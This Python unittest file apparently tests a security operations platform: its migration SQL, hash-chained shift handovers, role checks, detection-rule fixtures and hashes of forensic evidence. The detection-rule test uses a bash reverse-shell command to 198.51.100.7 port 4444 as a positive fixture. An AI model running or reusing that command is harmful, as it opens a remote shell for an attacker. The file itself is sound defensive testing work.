"""Phase 1 Existing Cybersecurity Core Hardening Tests (Track A).

Verifies:
1. Migration 032 SQL security invariants (FORCE RLS, WITH CHECK, WORM triggers, rollback guard).
2. SOC Shift Handover WORM registry, RBAC/ABAC, portal scoping, vendor/independent isolation,
   and idempotency replay / conflict handling.
3. Detection Rule deterministic Sigma fixture validation (positive/negative fixtures, 404, 403).
4. Forensic Evidence SHA-256 constant-time digest and custody link verification (true/false, 403).
"""
from __future__ import annotations

import hashlib
import json
import pathlib
import sys
import unittest
from types import SimpleNamespace

API_ROOT = pathlib.Path(__file__).resolve().parents[1]
REPO_ROOT = API_ROOT.parent.parent
if str(API_ROOT) not in sys.path:
    sys.path.insert(0, str(API_ROOT))

from app.core.idempotency import IdempotencyStore  # noqa: E402
from app.core.security import ActorPrincipal  # noqa: E402
from app.detection.engine import DetectionEngine, load_rules_from_directory  # noqa: E402
from app.handlers.soc_core_hardening import (  # noqa: E402
    GENESIS_HASH,
    HTTPException,
    Response,
    handle_create_shift_handover,
    handle_list_shift_handovers,
    handle_validate_rule_fixtures,
    handle_verify_custody_hash,
    shift_handover_registry,
)


TENANT_A = "gov-central"
TENANT_B = "bd-bank-01"


def _actor(
    sub: str,
    *,
    role: str = "soc_lead",
    tenant_id: str = TENANT_A,
    mfa_verified: bool = True,
    org_type: str = "government",
) -> ActorPrincipal:
    return ActorPrincipal(
        sub=sub,
        role=role,
        tenant_id=tenant_id,
        mfa_verified=mfa_verified,
        org_type=org_type,
        governance_role="RL-I01" if org_type == "independent" else "RL-V01" if org_type == "vendor" else None,
    )


class TestPhase1CoreHardening(unittest.TestCase):
    def setUp(self) -> None:
        shift_handover_registry.reset()
        self.idempotency_store = IdempotencyStore()
        rules = load_rules_from_directory(API_ROOT / "rules")
        self.detection_engine = DetectionEngine(rules)

    def test_migration_032_and_rollback_invariants(self) -> None:
        mig_path = REPO_ROOT / "database" / "migrations" / "032_soc_shift_handovers.sql"
        down_path = (
            REPO_ROOT
            / "database"
            / "migrations"
            / "rollbacks"
            / "032_soc_shift_handovers.down.sql"
        )
        self.assertTrue(mig_path.exists())
        self.assertTrue(down_path.exists())

        sql = mig_path.read_text(encoding="utf-8")
        self.assertIn("ENABLE ROW LEVEL SECURITY", sql)
        self.assertIn("FORCE ROW LEVEL SECURITY", sql)
        self.assertIn("WITH CHECK", sql)
        self.assertIn("trg_immutable_soc_shift_handovers", sql)
        self.assertIn("trg_immutable_soc_shift_handover_audit", sql)
        self.assertIn("GRANT SELECT, INSERT ON soc.soc_shift_handovers TO govshield_runtime", sql)

        down_sql = down_path.read_text(encoding="utf-8")
        self.assertIn("govshield.confirm_rollback", down_sql)
        self.assertIn("DROP TABLE IF EXISTS soc.soc_shift_handover_audit", down_sql)

    def test_shift_handover_worm_chain_idempotency_and_rbac(self) -> None:
        analyst_a = _actor("soc-analyst-1", role="soc_analyst", mfa_verified=False)
        lead_a = _actor("soc-lead-1", role="soc_lead", mfa_verified=True)
        vendor = _actor("vendor-1", role="soc_lead", org_type="vendor", mfa_verified=True)
        auditor = _actor("aud-1", role="auditor_readonly", org_type="independent", mfa_verified=True)
        cross_tenant = _actor("soc-analyst-b", role="soc_analyst", tenant_id=TENANT_B)

        req1 = SimpleNamespace(
            tenant_id=TENANT_A,
            shift_code="ALPHA-NIGHT",
            incoming_analyst="analyst.rahman",
            open_critical_count=2,
            open_high_count=5,
            handover_notes="Active C2 beacon triage handed over with containment ticket #INC-402.",
        )
        resp1 = Response()
        res1 = handle_create_shift_handover(
            actor=analyst_a,
            body=req1,
            idempotency_store=self.idempotency_store,
            response=resp1,
            idempotency_key="shift-key-0001",
        )
        h1 = res1["handover"]
        self.assertEqual(h1["prev_hash"], GENESIS_HASH)
        self.assertEqual(h1["outgoing_operator"], "soc-analyst-1")

        # Idempotent replay returns same handover + header
        replay_resp = Response()
        replay = handle_create_shift_handover(
            actor=analyst_a,
            body=req1,
            idempotency_store=self.idempotency_store,
            response=replay_resp,
            idempotency_key="shift-key-0001",
        )
        self.assertEqual(replay["handover"]["id"], h1["id"])
        self.assertEqual(replay_resp.headers.get("X-Idempotency-Replay"), "true")

        # Reused key with different payload must fail with 409 Conflict
        with self.assertRaises(HTTPException) as conflict_ctx:
            handle_create_shift_handover(
                actor=analyst_a,
                body=SimpleNamespace(
                    tenant_id=TENANT_A,
                    shift_code="BRAVO-MORNING",
                    incoming_analyst="analyst.karim",
                    open_critical_count=0,
                    open_high_count=1,
                    handover_notes="Different payload under reused idempotency key should conflict.",
                ),
                idempotency_store=self.idempotency_store,
                idempotency_key="shift-key-0001",
            )
        self.assertEqual(conflict_ctx.exception.status_code, 409)

        # Second legitimate handover chains prev_hash to first entry_hash
        res2 = handle_create_shift_handover(
            actor=lead_a,
            body=SimpleNamespace(
                tenant_id=TENANT_A,
                shift_code="BRAVO-DAY",
                incoming_analyst="analyst.sultana",
                open_critical_count=1,
                open_high_count=3,
                handover_notes="Morning shift briefing complete; awaiting dual-control containment approval.",
            ),
            idempotency_store=self.idempotency_store,
            idempotency_key="shift-key-0002",
        )
        h2 = res2["handover"]
        self.assertEqual(h2["prev_hash"], h1["entry_hash"])
        check_payload = {k: v for k, v in h2.items() if k != "entry_hash"}
        expected_hash = hashlib.sha256(
            json.dumps(check_payload, sort_keys=True, separators=(",", ":")).encode("utf-8")
        ).hexdigest()
        self.assertEqual(h2["entry_hash"], expected_hash)

        listed = handle_list_shift_handovers(actor=analyst_a, tenant_id=TENANT_A)
        self.assertEqual(listed["count"], 2)
        self.assertEqual(listed["handovers"][0]["id"], h2["id"])

        # Vendor, independent auditor, and cross-tenant actors must be blocked
        for denied in (vendor, auditor, cross_tenant):
            with self.assertRaises(HTTPException) as ctx:
                handle_create_shift_handover(
                    actor=denied,
                    body=req1,
                    idempotency_store=self.idempotency_store,
                    idempotency_key="shift-key-denied",
                )
            self.assertEqual(ctx.exception.status_code, 403)

    def test_rule_fixture_validation_positive_negative_and_rbac(self) -> None:
        lead = _actor("det-lead-1", role="soc_lead", mfa_verified=True)
        analyst = _actor("soc-analyst-1", role="soc_analyst", mfa_verified=False)

        positive = {
            "event_type": "process_exec",
            "host": {"hostname": "app-bd-01"},
            "payload": {"cmdline": "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"},
        }
        negative = {
            "event_type": "process_exec",
            "host": {"hostname": "app-bd-01"},
            "payload": {"cmdline": "/usr/bin/systemctl status nginx"},
        }

        res = handle_validate_rule_fixtures(
            actor=lead,
            detection_engine=self.detection_engine,
            rule_id="gs-proc-reverse-shell-004",
            body=SimpleNamespace(
                tenant_id=TENANT_A,
                positive_event=positive,
                negative_event=negative,
            ),
        )
        self.assertTrue(res["validated"])
        self.assertTrue(res["positive_fixture"]["passed"])
        self.assertTrue(res["negative_fixture"]["passed"])

        # False positive in negative fixture causes validated=False
        failed_neg = handle_validate_rule_fixtures(
            actor=lead,
            detection_engine=self.detection_engine,
            rule_id="gs-proc-reverse-shell-004",
            body=SimpleNamespace(
                tenant_id=TENANT_A,
                positive_event=positive,
                negative_event=positive,
            ),
        )
        self.assertFalse(failed_neg["validated"])
        self.assertFalse(failed_neg["negative_fixture"]["passed"])

        # Unknown rule -> 404
        with self.assertRaises(HTTPException) as not_found_ctx:
            handle_validate_rule_fixtures(
                actor=lead,
                detection_engine=self.detection_engine,
                rule_id="gs-nonexistent-999",
                body=SimpleNamespace(tenant_id=TENANT_A, positive_event=positive, negative_event=None),
            )
        self.assertEqual(not_found_ctx.exception.status_code, 404)

        # soc_analyst lacks rules:manage -> 403
        with self.assertRaises(HTTPException) as denied_ctx:
            handle_validate_rule_fixtures(
                actor=analyst,
                detection_engine=self.detection_engine,
                rule_id="gs-proc-reverse-shell-004",
                body=SimpleNamespace(tenant_id=TENANT_A, positive_event=positive, negative_event=None),
            )
        self.assertEqual(denied_ctx.exception.status_code, 403)

    def test_forensic_custody_verify_hash_and_access_control(self) -> None:
        lead = _actor("forensic-lead-1", role="soc_lead", mfa_verified=True)
        auditor = _actor("auditor-1", role="auditor_readonly", mfa_verified=True)
        analyst = _actor("soc-analyst-1", role="soc_analyst", mfa_verified=False)

        sample_payload = "GovShield-Evidence-Package::CASE-2027-01::disk-image-manifest"
        expected_digest = hashlib.sha256(sample_payload.encode("utf-8")).hexdigest()
        prev_custody = "a" * 64

        res = handle_verify_custody_hash(
            actor=lead,
            body=SimpleNamespace(
                tenant_id=TENANT_A,
                evidence_id="ev-bd-001",
                payload_utf8=sample_payload,
                expected_sha256=expected_digest,
                prev_custody_hash=prev_custody,
            ),
        )
        self.assertTrue(res["digest_valid"])
        self.assertEqual(res["computed_sha256"], expected_digest)
        expected_link = hashlib.sha256(
            f"{prev_custody}:ev-bd-001:{expected_digest}".encode("utf-8")
        ).hexdigest()
        self.assertEqual(res["custody_link_hash"], expected_link)

        # Tampered digest fails constant-time check
        bad_res = handle_verify_custody_hash(
            actor=auditor,
            body=SimpleNamespace(
                tenant_id=TENANT_A,
                evidence_id="ev-bd-001",
                payload_utf8=sample_payload + "-tampered",
                expected_sha256=expected_digest,
                prev_custody_hash=None,
            ),
        )
        self.assertFalse(bad_res["digest_valid"])
        self.assertIsNone(bad_res["custody_link_hash"])

        # Analyst lacks forensics portal & audit_logs:read -> 403
        with self.assertRaises(HTTPException) as denied_ctx:
            handle_verify_custody_hash(
                actor=analyst,
                body=SimpleNamespace(
                    tenant_id=TENANT_A,
                    evidence_id="ev-bd-001",
                    payload_utf8=sample_payload,
                    expected_sha256=expected_digest,
                    prev_custody_hash=None,
                ),
            )
        self.assertEqual(denied_ctx.exception.status_code, 403)


if __name__ == "__main__":
    unittest.main()
